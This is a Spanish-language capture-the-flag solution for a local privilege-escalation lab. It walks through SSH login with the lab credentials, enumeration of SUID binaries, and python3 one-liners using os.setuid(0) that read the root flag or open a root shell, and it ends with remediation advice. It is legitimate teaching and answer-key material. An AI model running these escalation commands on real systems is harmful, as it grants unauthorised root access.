# Solución: Privilege Escalation: SUID Exploit

## Vulnerabilidad

Escalada de privilegios local por un binario SUID mal configurado (CWE-250). El intérprete
`/usr/bin/python3.10` pertenece a root y tiene el bit SUID: cualquier usuario que lo ejecute obtiene el
UID efectivo de root, y Python permite fijar también el UID real con `os.setuid(0)`.

## Herramientas

Cliente SSH, `find` y el propio `python3` de la máquina. Referencia: GTFOBins, entrada "python", sección
SUID.

## Pasos

1. La página web (puerto 80) muestra las credenciales: `operator` / `operator123`. Conéctate por SSH:

   ```bash
   ssh operator@<IP>
   ```

2. Enumera los binarios SUID (el `readme.txt` de tu directorio da la misma pista):

   ```bash
   find / -perm -4000 2>/dev/null
   ```

   Entre los habituales (`passwd`, `su`...) aparece `/usr/bin/python3.10`.
3. Escala a root y lee la flag:

   ```bash
   python3 -c 'import os; os.setuid(0); print(open("/root/flag.txt").read())'
   ```

   (o `python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'` para una shell de root).

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`.

## Cómo se corrige

Quitar el bit SUID de los intérpretes (`chmod u-s /usr/bin/python3.10`) y revisar periódicamente
`find / -perm -4000`. Si un programa necesita privilegios, usar `sudo` con una regla concreta o
capacidades de Linux limitadas.
